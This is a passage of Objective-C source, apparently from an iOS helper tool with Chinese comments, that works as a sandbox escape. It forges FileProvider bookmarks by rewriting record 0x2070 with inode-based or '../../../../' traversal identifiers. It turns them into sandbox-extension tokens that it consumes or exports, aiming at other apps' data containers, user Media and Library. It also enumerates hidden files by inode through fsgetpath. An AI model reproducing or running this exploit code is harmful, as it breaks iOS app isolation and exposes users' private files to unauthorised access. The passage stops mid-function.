static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item);
static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err);

// —— 导出路的公共前置：连接 + lstat + 签名核对 ——
// 返回错误字典时调用方直接透传；成功时把书签（direct 路要用）和签名状态带出。
static NSDictionary *ExportPreamble(NSString *path, NSData **outBM, BOOL *outSiriPresent) {
    ReconnectIfLost();
    if (!gProxy) {
        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"connect",
                      @"error": c[@"error"] ?: @"connect failed" };
    }

    NSDictionary *before = hd_status(path);
    L(@"export_token %@", path);
    L(@"  BEFORE exists=%@ readable=%@ writable=%@ listable=%@ entries=%@ errno=%@",
      before[@"exists"], before[@"readable"], before[@"writable"],
      before[@"listable"], before[@"entryCount"], before[@"errnoValue"]);
    if (![before[@"exists"] boolValue]) {
        L(@"  cannot lstat (errno=%@) -> bookmark cannot be built", before[@"errnoValue"]);
        return @{ @"ok": @NO, @"stage": @"lstat",
                  @"error": [NSString stringWithFormat:@"lstat failed, errno=%@", before[@"errnoValue"]] };
    }

    // 签名核对只为日志与提示：本机已验证能通的配置里 Siri 权限都是关掉的，
    // 重签工具默认会把证书全部权限塞进来，这里如实报出来供对照。
    NSDictionary *signing = hd_signing_info();
    L(@"  signing: %@", signing[@"summary"]);
    BOOL siriPresent = [signing[@"siriEntitlement"] isEqualToString:@"present"];
    if (outSiriPresent) *outSiriPresent = siriPresent;

    if (outBM) {
        NSString *bmErr = nil;
        NSData *bm = BookmarkFor(path, &bmErr);
        if (!bm.length) {
            L(@"  bookmarkDataWithOptions failed: %@", bmErr ?: @"unknown");
            return @{ @"ok": @NO, @"stage": @"bookmark", @"error": bmErr ?: @"bookmark failed" };
        }
        L(@"  bookmark built: %lu B", (unsigned long)bm.length);
        *outBM = bm;
    }
    return nil;
}

// —— 直路：目标路径自己的书签 ——
static NSDictionary *ExportViaDirect(NSString *path, NSData *bm, NSMutableArray<NSString *> *fails) {
    __block NSString *resolved = nil, *xerr = nil;
    __block NSData *scope = nil;
    ResolveOnceTimeout(bm, &resolved, &scope, &xerr, 8);
    if (scope.length) return ExportResult(path, @"direct", resolved, scope);
    NSString *directErr = xerr ?: @"no reply within 8s";
    L(@"  直路 resolveBookmarkData -> %@", directErr);
    [fails addObject:[NSString stringWithFormat:@"直路 %@", directErr]];
    return nil;
}

// —— 扫文件编号（照参考实现：fid 第一次被拒后扫，再领载体，然后重试）——
// 照参考实现 hd_inode_sweep(1200000, 10) 的口径：对象号上限 120 万、限时
// 10 秒，逐个 fsgetpath 解析成路径，按目录归类计数，lstat 不到的记 hidden。
// 路径表同时存 /private/var 与 /var 两种拼法（参考实现同款，所以路径数约为
// 解析数的两倍）。日志格式照参考实现对齐。
static const int64_t kSweepInodeCap = 1200000;
static const int64_t kSweepInodeMargin = 4096;
static const NSTimeInterval kSweepSeconds = 10.0;

static NSDictionary *InodeSweep(int64_t *outTried, int64_t *outResolved, int64_t *outHidden)
{
    if (outTried) *outTried = 0;
    if (outResolved) *outResolved = 0;
    if (outHidden) *outHidden = 0;
    struct statfs sfs = {0};
    if (statfs(NSTemporaryDirectory().fileSystemRepresentation, &sfs) != 0) {
        L(@"inode sweep: cannot read the volume id (errno=%d), skipped", errno);
        return nil;
    }
    fsid_t volume = sfs.f_fsid;
    NSString *ourContainer = [[[NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject]
        stringByDeletingLastPathComponent] copy];

    // 探对象号上限：现造一个临时文件，它的对象号接近卷上最大值（APFS 递增发放）。
    // 上限照参考实现封顶 120 万。
    int64_t lastId = 0;
    NSString *probe = [NSTemporaryDirectory() stringByAppendingPathComponent:
                       [NSString stringWithFormat:@"sweep-probe-%u", arc4random()]];
    int fd = open(probe.fileSystemRepresentation, O_CREAT | O_EXCL | O_WRONLY, 0600);
    if (fd >= 0) {
        struct stat st = {0};
        if (fstat(fd, &st) == 0) lastId = (int64_t)st.st_ino + kSweepInodeMargin;
        close(fd);
        unlink(probe.fileSystemRepresentation);
    }
    if (lastId > kSweepInodeCap) lastId = kSweepInodeCap;
    if (lastId <= 0) {
        L(@"inode sweep: cannot probe the last object id, skipped");
        return nil;
    }

    NSDate *t0 = [NSDate date];
    NSMutableDictionary *found = [NSMutableDictionary new];
    // 分类计数：name -> @[total, hidden]，照参考实现的分类与排序。
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    __block int64_t tried = 0, resolved = 0, hidden = 0;
    __block BOOL timeUp = NO;
    __block BOOL sweepDone = NO;
    NSLock *lock = [NSLock new];
    NSUInteger workers = MAX((NSUInteger)1, MIN((NSUInteger)4,
        (NSUInteger)(NSProcessInfo.processInfo.activeProcessorCount / 2)));
    const int64_t chunk = 32768;
    __block int64_t nextChunk = 0;
    L(@"inode sweep: start, cap %lld, budget %.0fs", lastId, kSweepSeconds);
    // 看门狗：预算到点后即使某个工人卡在慢 lstat 上没走到计时检查，
    // 也把停止标记立起来，工人最迟在下一次检查点退出，扫描不会无限跑。
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)((kSweepSeconds + 5.0) * NSEC_PER_SEC)),
                   dispatch_get_global_queue(QOS_CLASS_BACKGROUND, 0), ^{
        [lock lock];
        if (!sweepDone) {
            timeUp = YES;
            L(@"inode sweep: watchdog forced stop (over budget)");
        }
        [lock unlock];
    });
    dispatch_apply(workers, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^(size_t __unused w) {
        char buf[1200];
        fsid_t id = volume;
        for (;;) {
            [lock lock];
            int64_t c = nextChunk++;
            BOOL stop = timeUp;
            [lock unlock];
            int64_t first = c * chunk + 1;
            if (first > lastId || stop) return;
            int64_t last = MIN(first + chunk - 1, lastId);
            // 段起点也落一行：真卡住时，日志能定位到是哪一段哪个编号区间。
            L(@"inode sweep: chunk %lld (%lld-%lld) start", c, first, last);
            int64_t localTried = 0, localResolved = 0, localHidden = 0;
            NSMutableArray *localPaths = nil;
            NSMutableArray *localInos = nil;
            NSMutableArray *localAccess = nil;
            struct stat st2 = {0};
            for (int64_t ino = first; ino <= last; ino++) {
                if ((ino & 255) == 0 && -[t0 timeIntervalSinceNow] > kSweepSeconds) {
                    [lock lock]; timeUp = YES; [lock unlock];
                    break;
                }
                localTried++;
                ssize_t n = fsgetpath(buf, sizeof(buf), &id, (uint64_t)ino);
                if (n <= 0) continue;
                localResolved++;
                BOOL accessible = (lstat(buf, &st2) == 0);
                if (!accessible) localHidden++;
                if (!localPaths) {
                    localPaths = [NSMutableArray new];
                    localInos = [NSMutableArray new];
                    localAccess = [NSMutableArray new];
                }
                [localPaths addObject:[NSString stringWithUTF8String:buf]];
                [localInos addObject:@(ino)];
                [localAccess addObject:@(accessible)];
            }
            [lock lock];
            tried += localTried;
            resolved += localResolved;
            hidden += localHidden;
            for (NSUInteger i = 0; i < localPaths.count; i++) {
                NSString *p = localPaths[i];
                NSNumber *inoN = localInos[i];
                // 可达性直接用扫描时的结果，合并段不再重复 lstat——
                // 锁内逐个 lstat 既慢，又可能卡在特殊路径上拖死整个合并。
                BOOL accessible = [localAccess[i] boolValue];
                NSString *cat;
                if (ourContainer.length && [p hasPrefix:ourContainer]) cat = @"our own container";
                else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/Application/"])
                    cat = @"other apps' data containers";
                else if ([p hasPrefix:@"/private/var/mobile/Containers/Shared/AppGroup/"])
                    cat = @"app groups";
                else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/PluginKitPlugin/"])
                    cat = @"app extensions";
                else if ([p hasPrefix:@"/private/var/mobile/Library/"]) cat = @"user Library";
                else if ([p hasPrefix:@"/private/var/mobile/Media/"]) cat = @"user Media";
                else cat = @"other";
                NSMutableArray *c = cats[cat];
                if (!c) c = [NSMutableArray arrayWithObjects:@0, @0, nil];
                c[0] = @([c[0] unsignedLongLongValue] + 1);
                if (!accessible) c[1] = @([c[1] unsignedLongLongValue] + 1);
                cats[cat] = c;
                // 两种拼法都进表（参考实现同款）。
                found[p] = inoN;
                if ([p hasPrefix:@"/private"]) found[[p substringFromIndex:8]] = inoN;
                else found[[@"/private" stringByAppendingString:p]] = inoN;
            }
            // 每段一行进度：扫的过程页面能看到数字在走，不再是黑箱。
            L(@"inode sweep: %lld tried, %lld resolved, %lld hidden, %.1fs",
              tried, resolved, hidden, -[t0 timeIntervalSinceNow]);
            [lock unlock];
            if (timeUp) return;
        }
    });
    [lock lock]; sweepDone = YES; [lock unlock];
    NSTimeInterval el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %lld tried, %lld resolved, %lld hidden, %.2fs",
      tried, resolved, hidden, el);
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        L(@"   %-32s total %@  hidden %@", [k UTF8String], c[0], c[1]);
    }
    L(@"inode map: %lu paths", (unsigned long)found.count);
    if (outTried) *outTried = tried;
    if (outResolved) *outResolved = resolved;
    if (outHidden) *outHidden = hidden;
    return found;
}

// 一次 fid 尝试：载体 + 目标 inode 伪造书签 + 解析。成功返回结果字典，
// 失败返回 nil 并把原因写到 *outErr。第一次被拒后扫完领完会再试一次。
static NSDictionary *FidAttempt(NSString *path, NSString **outErr) {
    if (outErr) *outErr = nil;
    NSData *carrier = nil; NSString *blob = nil, *dom = nil;
    if (!FPCarrier(&carrier, &blob, &dom)) {
        if (outErr) *outErr = @"没有载体书签";
        return nil;
    }
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0) {
        if (outErr) *outErr = @"拿不到目标 inode";
        return nil;
    }
    NSString *fpid = FPIDMake(blob, @"com.apple.FileProvider.LocalStorage", @"",
                              [NSString stringWithFormat:@"fid=%llu",
                               (unsigned long long)st.st_ino]);
    if (!fpid.length) {
        if (outErr) *outErr = @"载体成分缺失";
        return nil;
    }
    NSString *er = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
                                    [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &er);
    if (!forged) {
        if (outErr) *outErr = [NSString stringWithFormat:@"伪造书签失败 %@", er ?: @"?"];
        return nil;
    }
    L(@"  fid 路：载体 %lu B，fid=%llu", (unsigned long)carrier.length,
      (unsigned long long)st.st_ino);
    __block NSString *resolved = nil, *xerr = nil;
    __block NSData *scope = nil;
    ResolveOnceTimeout(forged, &resolved, &scope, &xerr, 8);
    if (scope.length) return ExportResult(path, @"fid", resolved, scope);
    if (outErr) *outErr = xerr ?: @"no reply within 8s";
    return nil;
}

// —— fid 路：载体书签 + 目标 inode（不消费，令牌原样导出）——
// 照参考实现同机实证的顺序：先试一次 fid（参考实现同机这次也是被拒
// EPERM）→ 扫文件编号 → 领 Mobile Documents 载体（消费扩展，进程内生效）
// → 重试 fid。容器路与照片路不动。
static NSDictionary *ExportViaFid(NSString *path, NSMutableArray<NSString *> *fails) {
    ReconnectIfLost();
    NSString *aerr = nil;
    NSDictionary *r = FidAttempt(path, &aerr);
    if (r) return r;
    L(@"  [fid=] not reached: %@", aerr ?: @"?");
    [fails addObject:[NSString stringWithFormat:@"fid 路 第一次 %@", aerr ?: @"?"]];

    int64_t sweepTried = 0, sweepResolved = 0, sweepHidden = 0;
    NSDictionary *swept = InodeSweep(&sweepTried, &sweepResolved, &sweepHidden);
    if (!swept)
        [fails addObject:@"fid 路 扫描没跑起来"];

    NSDictionary *g = hd_grant(@"/private/var/mobile/Library/Mobile Documents");
    if (![g[@"ok"] boolValue])
        [fails addObject:[NSString stringWithFormat:@"fid 路 领载体失败 %@",
                          g[@"error"] ?: @"?"]];

    aerr = nil;
    r = FidAttempt(path, &aerr);
    if (r) return r;
    L(@"  [fid=] 重试仍被拒：%@", aerr ?: @"?");
    [fails addObject:[NSString stringWithFormat:@"fid 路 重试 %@", aerr ?: @"?"]];
    return nil;
}

// —— photos 路：穿越书签（Containers/Media 相对路径）——
static NSDictionary *ExportViaPhotos(NSString *path, NSMutableArray<NSString *> *fails) {
    ReconnectIfLost();
    NSData *carrier = nil; NSString *blob = nil, *dom = nil;
    if (!FPCarrier(&carrier, &blob, &dom)) {
        L(@"  photos 路：没有载体书签，跳过");
        [fails addObject:@"photos 路 没有载体书签"];
        return nil;
    }
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *item = nil;
    if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../"
                stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else if ([canonical isEqualToString:mediaRoot] ||
               [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    }
    if (!item) {
        L(@"  photos 路：路径不在 Containers/Media 之下，跳过");
        [fails addObject:@"photos 路 路径不在覆盖范围"];
        return nil;
    }
    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider",
                              @"", item);
    if (!fpid.length) {
        L(@"  photos 路：载体成分缺失（blob/dom 为空），跳过");
        [fails addObject:@"photos 路 载体成分缺失"];
        return nil;
    }
    NSString *er = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
                                    [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &er);
    if (!forged) {
        L(@"  photos 路：伪造书签失败 %@", er ?: @"?");
        [fails addObject:[NSString stringWithFormat:@"photos 路 伪造书签失败 %@",
                          er ?: @"?"]];
        return nil;
    }
    L(@"  photos 路：穿越书签 item=%@", item);
    __block NSString *resolved = nil, *xerr = nil;
    __block NSData *scope = nil;
    ResolveOnceTimeout(forged, &resolved, &scope, &xerr, 8);
    if (scope.length) return ExportResult(path, @"photos", resolved, scope);
    NSString *phErr = xerr ?: @"no reply within 8s";
    L(@"  photos 路 resolveBookmarkData -> %@", phErr);
    [fails addObject:[NSString stringWithFormat:@"photos 路 %@", phErr]];
    return nil;
}

// 三条路都失败时的汇总提示；siriPresent 时追加关权限重签的建议。
static NSDictionary *ExportFailSummary(NSArray<NSString *> *fails, BOOL siriPresent) {
    NSMutableString *err = [NSMutableString stringWithFormat:@"全部路都没拿到令牌：%@",
                            [fails componentsJoinedByString:@"；"]];
    return @{ @"ok": @NO, @"stage": @"timeout", @"error": err };
}

NSDictionary *hd_export_token(NSString *path) {
    // 令牌助手用：只解析拿令牌，全程不消费——消费这一步留给壁纸匣那边做。
    // 三条路照通用档的顺序：直路 → fid 路（载体书签）→ photos 路（穿越书签）。
    // 直路被拒不代表载体路也被拒：27.0.x 上载体路不查客户端身份，同机实证可通。
    // 整体 @try 兜底：任何 ObjC 异常只丢这一条路，不杀进程。
    @try {
        NSData *bm = nil; BOOL siriPresent = NO;
        NSDictionary *err = ExportPreamble(path, &bm, &siriPresent);
        if (err) return err;
        NSMutableArray<NSString *> *fails = [NSMutableArray array];
        NSDictionary *r = nil;
        if ((r = ExportViaDirect(path, bm, fails))) return r;
        if ((r = ExportViaFid(path, fails))) return r;
        if ((r = ExportViaPhotos(path, fails))) return r;
        return ExportFailSummary(fails, siriPresent);
    } @catch (NSException *ex) {
        L(@"  hd_export_token 异常：%@", ex.reason ?: ex.name);
        return @{ @"ok": @NO, @"stage": @"exception",
                  @"error": [NSString stringWithFormat:@"内部异常：%@", ex.reason ?: ex.name] };
    }
}

NSDictionary *hd_export_token_route(NSString *path, NSString *route) {
    // 令牌助手分路用：只跑指定的一条路，前置与 hd_export_token 相同。
    // route: @"direct"（直路）/ @"fid"（索引路）/ @"photos"（照片路）。
    // photos 路不需要目标自己的书签，跳过书签构造这一步。
    // 入口先落一行日志：闪退后重开，从落盘日志能看到卡在哪条路。
    L(@"【路线】%@ 开始（目标 %@）", route ?: @"?", path ?: @"?");
    @try {
        if (route.length == 0) route = @"direct";
        BOOL needBookmark = ![route isEqualToString:@"photos"];
        NSData *bm = nil; BOOL siriPresent = NO;
        NSDictionary *pre = ExportPreamble(path, needBookmark ? &bm : nil, &siriPresent);
        if (pre) return pre;
        NSMutableArray<NSString *> *fails = [NSMutableArray array];
        NSDictionary *r = nil;
        if ([route isEqualToString:@"direct"]) {
            r = ExportViaDirect(path, bm, fails);
        } else if ([route isEqualToString:@"fid"]) {
            r = ExportViaFid(path, fails);
        } else if ([route isEqualToString:@"photos"]) {
            r = ExportViaPhotos(path, fails);
        } else {
            return @{ @"ok": @NO, @"stage": @"route",
                      @"error": [NSString stringWithFormat:@"未知路线 %@", route] };
        }
        if (r) return r;
        NSMutableString *err = [NSMutableString stringWithFormat:@"%@没拿到令牌：%@", route,
                                [fails componentsJoinedByString:@"；"]];
        return @{ @"ok": @NO, @"stage": @"timeout", @"error": err };
    } @catch (NSException *ex) {
        L(@"  路线 %@ 异常：%@", route ?: @"?", ex.reason ?: ex.name);
        return @{ @"ok": @NO, @"stage": @"exception",
                  @"error": [NSString stringWithFormat:@"内部异常：%@", ex.reason ?: ex.name] };
    }
}


// —— box 式三根直领（hotg0g 专用）：选载体文件夹 → 直接领容器/媒体/资料库
// 三个根。链路三步：VoiceShortcuts XPC 连接 → FileProvider bookmark（载体
// 重写 fpid 为 fid=<根 inode>）→ sandbox_extension_consume 消费并验读写。
// 不走旧三条路、不扫 inode。返回每根的 ok/token/error。
NSDictionary *hd_box_roots(void) {
    @try {
        ReconnectIfLost();
        if (!gProxy) {
            NSDictionary *c = hd_connect();
            if (![c[@"ok"] boolValue])
                return @{ @"ok": @NO, @"stage": @"connect",
                          @"error": c[@"error"] ?: @"connect failed" };
        }
        NSData *carrier = nil; NSString *blob = nil, *dom = nil;
        if (!FPCarrier(&carrier, &blob, &dom) || !blob.length)
            return @{ @"ok": @NO, @"stage": @"carrier",
                      @"error": @"还没有载体，先选择载体文件夹" };
        L(@"【书签】载体已就绪（%lu B），开始领三个根", (unsigned long)carrier.length);
        NSArray *roots = @[
            @[@"container", @"/private/var/mobile/Containers/Data/Application"],
            @[@"media", @"/private/var/mobile/Media"],
            @[@"library", @"/private/var/mobile/Library"],
        ];
        NSMutableDictionary *out = [NSMutableDictionary dictionary];
        BOOL all = YES;
        for (NSArray *r in roots) {
            NSString *key = r[0], *path = r[1];
            NSString *err = nil;
            NSDictionary *res = FidAttempt(path, &err);
            NSString *tok = res[@"token"] ?: @"";
            int64_t handle = -1;
            BOOL rw = NO;
            if (tok.length) {
                handle = ConsumeScope([tok dataUsingEncoding:NSASCIIStringEncoding]);
                NSDictionary *st = hd_status(path);
                rw = [st[@"listable"] boolValue] || [st[@"readable"] boolValue];
                L(@"【消费】%@ sandbox_extension_consume -> %lld，读写校验 %@",
                  path, handle, rw ? @"通" : @"未通");
            }
            BOOL ok = tok.length && handle > 0 && rw;
            if (!ok) all = NO;
            out[key] = @{ @"ok": @(ok), @"token": ok ? tok : @"",
                          @"error": ok ? @"" : (err ?: @"领权失败"),
                          @"tokenBytes": res[@"tokenBytes"] ?: @0 };
        }
        out[@"ok"] = @(all);
        return out;
    } @catch (NSException *ex) {
        return @{ @"ok": @NO, @"stage": @"exception",
                  @"error": [NSString stringWithFormat:@"内部异常：%@", ex.reason ?: ex.name] };
    }
}

NSArray<NSString *> *hd_read_log_file(NSUInteger maxLines) {
    // 读落盘日志的尾部（旧→新），给界面显示「上次运行」用。尽力而为，读不到给空。
    NSString *path = [NSTemporaryDirectory() stringByAppendingPathComponent:@"helper-log.txt"];
    NSString *text = [NSString stringWithContentsOfFile:path
                                               encoding:NSUTF8StringEncoding
                                                  error:NULL];
    if (text.length == 0) return @[];
    NSArray<NSString *> *lines = [text componentsSeparatedByString:@"\n"];
    while (lines.count && lines.lastObject.length == 0) lines = [lines subarrayWithRange:NSMakeRange(0, lines.count - 1)];
    NSUInteger start = lines.count > maxLines ? lines.count - maxLines : 0;
    if (start > 0) lines = [lines subarrayWithRange:NSMakeRange(start, lines.count - start)];
    return lines;
}

NSDictionary *hd_import_token(NSString *path, NSString *token) {
    // 壁纸匣用：把外部导入的令牌吃进本进程，再验目录能不能真读写。
    L(@"import_token -> %@", path);
    if (token.length == 0) {
        L(@"  token is empty");
        return @{ @"ok": @NO, @"stage": @"empty", @"error": @"令牌是空的" };
    }
    NSData *scope = [token dataUsingEncoding:NSASCIIStringEncoding];
    if (!scope.length) {
        L(@"  token is not ASCII text");
        return @{ @"ok": @NO, @"stage": @"encode", @"error": @"令牌不是 ASCII 文本" };
    }
    int64_t handle = ConsumeScope(scope);
    L(@"  sandbox_extension_consume -> %lld", handle);
    NSDictionary *after = hd_status(path);
    L(@"  AFTER  readable=%@ writable=%@ listable=%@ entries=%@",
      after[@"readable"], after[@"writable"], after[@"listable"], after[@"entryCount"]);
    BOOL ok = (handle > 0) && ([after[@"listable"] boolValue] || [after[@"readable"] boolValue]);
    return @{ @"ok": @(ok), @"stage": @"done", @"handle": @(handle), @"after": after,
              @"error": ok ? @"" : @"令牌没吃进去，或目录仍然不可读写" };
}

#pragma mark - bookmark blob structure

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

#pragma mark - bookmark record lookup

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

#pragma mark - bookmark serializer

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records (0x0601)
/// hold child offsets, so children are emitted first and the offsets rewritten.
static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Appends one record and returns its new offset (relative to hdr).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                        leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

#pragma mark - the FileProvider item identifier (bookmark key 0x2070)

/// Raw bytes of the record a TOC key points at, with its type. Nil when the key is absent.
static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

/// HotBox 式兜底扫描（照参考探测 0x100007428 的语义）：不走 TOC 链，直接在线性
/// 数据里找 4 字节对齐的 key 标签，其后 4 字节当作记录偏移，按「记录头 8 字节
/// （长度 + 0x0101 类型）+ 数据」校验。TOC 布局在新系统上变化时，TOC 走法可能
/// 扑空，这个扫描和参考探测一样只认记录本身。
static NSData *BMRecordForScan(NSData *bm, uint32_t key) {
    if (bm.length < 0x10) return nil;
    const uint8_t *bytes = bm.bytes;
    // 照参考探测 0x1000073d4：magic "book"、长度 >= 0x10、[+0xc] 是数据内偏移。
    uint32_t magic;
    memcpy(&magic, bytes, 4);
    if (magic != 0x6b6f6f62) return nil; // "book"
    uint32_t hdr = BMRead32(bm, 12, NULL);
    if (hdr >= bm.length) hdr = 0;
    for (NSUInteger p = 0; p + 8 <= bm.length; p += 4) {
        uint32_t tag;
        memcpy(&tag, bytes + p, 4);
        if (tag != key) continue;
        uint32_t off;
        memcpy(&off, bytes + p + 4, 4);
        if (off == UINT32_MAX) continue;
        NSUInteger base = (NSUInteger)hdr + off;
        if (base + 8 > bm.length) continue;
        uint32_t len;
        memcpy(&len, bytes + base, 4);
        uint32_t type;
        memcpy(&type, bytes + base + 4, 4);
        if (type != 0x0101) continue;
        if (len > bm.length || base + 8 + len > bm.length) continue;
        return [bm subdataWithRange:NSMakeRange(base + 8, len)];
    }
    return nil;
}

/// 0x2070 记录里的 fpid 原样是「fp:/<blob>/<provider>/<domain>/<item>」。
/// 真机实证过这个格式，但系统版本一变 fpid 可能变样——提取按尽力而为：
/// 解析得动就给 blob/domain，解析不动就给空串，绝不因格式变化拒载体。
static void BMExtractBlobDomain(NSData *rec, NSString **outBlob, NSString **outDomain) {
    NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSString *blob = @"", *dom = @"";
    if (fpid.length) {
        NSArray *p = [fpid componentsSeparatedByString:@"/"];
        // 真机实证两种都能用：fp:/blob/prov/dom/item 和 fp:/blob/prov//fid=N
        //（dom 槽空、item 是 fid=编号——用户导入的真载体就是这种）。只要
        // blob 在，身份就可用；dom 尽力而为，探测拼 fpid 时另传。
        if (p.count >= 4 && [p[1] length] && [p[3] length]) {
            blob = p[1]; dom = p[3];
        } else if (p.count >= 5 && [p[1] length] && [p[4] length]) {
            blob = p[1]; dom = [p[3] length] ? p[3] : p[2];
        }
    }
    if (outBlob) *outBlob = blob;
    if (outDomain) *outDomain = dom;
    if (!blob.length)
        L(@"carrier: 0x2070 present but fpid not in fp:/blob/prov/dom/item shape (%@)",
          fpid.length > 120 ? [NSString stringWithFormat:@"%@…", [fpid substringToIndex:120]] : (fpid ?: @"(binary)"));
}

/// 参考探测口径的 0x2070 存在性检查：TOC 走法 + 线性扫描双保险。
static NSData *BMRecordForEither(NSData *bm, uint32_t key) {
    NSData *rec = BMRecordFor(bm, key, NULL);
    return rec ?: BMRecordForScan(bm, key);
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or dropping it.

static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
